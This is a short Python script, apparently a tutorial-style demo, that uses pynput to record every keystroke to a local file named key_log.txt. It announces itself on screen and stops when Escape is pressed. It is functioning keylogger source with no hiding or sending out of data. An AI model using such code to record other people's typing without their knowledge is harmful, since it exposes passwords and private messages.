from pynput import keyboard

log_file = "key_log.txt"

def on_press(key):
    with open(log_file, "a") as f:
        try:
            f.write(key.char)
        except AttributeError:
            f.write(f" [{key}] ")

def on_release(key):
    if key == keyboard.Key.esc:
        print("Keylogger stopped.")
        return False

print("Keylogger started...")
print("Type something. Press ESC to stop.")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
